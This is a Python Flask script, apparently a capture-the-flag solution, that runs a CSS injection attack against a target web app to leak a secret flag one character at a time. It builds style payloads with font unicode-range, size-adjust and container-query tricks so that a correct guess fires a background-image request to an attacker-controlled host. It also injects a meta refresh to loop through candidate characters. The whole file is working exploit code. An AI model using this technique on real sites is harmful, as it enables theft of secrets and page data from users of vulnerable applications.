from flask import Flask, request, redirect
import urllib.parse
import sys
import os

app = Flask(__name__)

# ==========================================
MY_URL = "https://ctflagr.onrender.com"
TARGET_URL = "http://web:3000"
CHARSET = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_}"
KNOWN_FLAG = "tkbctf{"
# ==========================================

@app.route('/s')
def start():
    global KNOWN_FLAG
    KNOWN_FLAG = "tkbctf{"
    print("[*] Attack Started!", file=sys.stderr)
    return """<script>setTimeout(() => { window.location.href = '/n'; }, 500);</script>"""

@app.route('/n')
def next_char():
    global KNOWN_FLAG
    if KNOWN_FLAG.endswith("}"):
        print(f"Attack Finished! Flag: {KNOWN_FLAG}")
        return f"<h1>Attack Finished!</h1><p>Flag: {KNOWN_FLAG}</p>"

    current_pos = len(KNOWN_FLAG)
    req_pos = request.args.get('p', current_pos, type=int)

    # フラグが更新されていたら、探索インデックスを0（a）に戻す
    if req_pos < current_pos:
        char_idx = 0
        req_pos = current_pos
    else:
        char_idx = request.args.get('i', 0, type=int)

    if char_idx >= len(CHARSET):
        return "Not found. Please adjust width_px and try again."

    char = CHARSET[char_idx]
    safe_char = urllib.parse.quote(char)
    hex_code = hex(ord(char))[2:].upper()

    print(f"[*] Trying pos {current_pos+1} with char '{char}'", file=sys.stderr)

    # 20pxの等幅フォント(12px) + スペース(12px) = 1文字あたり24px の計算
    width_px = (current_pos + 1) * 24 

    css = f"""
    @font-face {{
        font-family: 'probe';
        src: local('monospace');
        unicode-range: U+{hex_code};
        size-adjust: 10000%;
    }}
    html {{
        container-type: inline-size;
        height: 100vh;
        overflow-y: auto;
        overflow-x: hidden;
    }}
    body::before {{
        content: var(--flag);
        display: block;
        font-family: monospace;
        font-size: 20px;
        white-space: pre-wrap;
        word-break: normal;
        width: {width_px}px;
    }}
    body::first-line {{
        font-family: 'probe', monospace;
    }}
    @container (max-width: 800px) {{
        body {{ background-image: url({MY_URL}/l?c={safe_char}&p={current_pos}) !important; }}
    }}
    """

    # URLサイズを最小化するために改行を削除
    css = css.replace('\n', '').replace('    ', '')
    sep_space = " "
    
    # 0.3秒間隔で「次の文字 (i+1)」へリダイレクトし続ける
    meta = f'</style><meta http-equiv="refresh" content="0.3;url={MY_URL}/n?p={current_pos}&i={char_idx+1}"><style>{css}'

    params = urllib.parse.urlencode({'css': meta, 'sep': sep_space})
    exploit_url = f"{TARGET_URL}/?{params}"
    
    return redirect(exploit_url)

@app.route('/l')
def leak():
    global KNOWN_FLAG
    char = request.args.get('c')
    pos = request.args.get('p', type=int)

    if char and pos == len(KNOWN_FLAG):
        KNOWN_FLAG += char
        print(f"[+] BOOM! Leaked: {KNOWN_FLAG}", file=sys.stderr)

    return b'GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00!\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;', 200, {'Content-Type': 'image/gif'}

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 10000))
    app.run(host='0.0.0.0', port=port)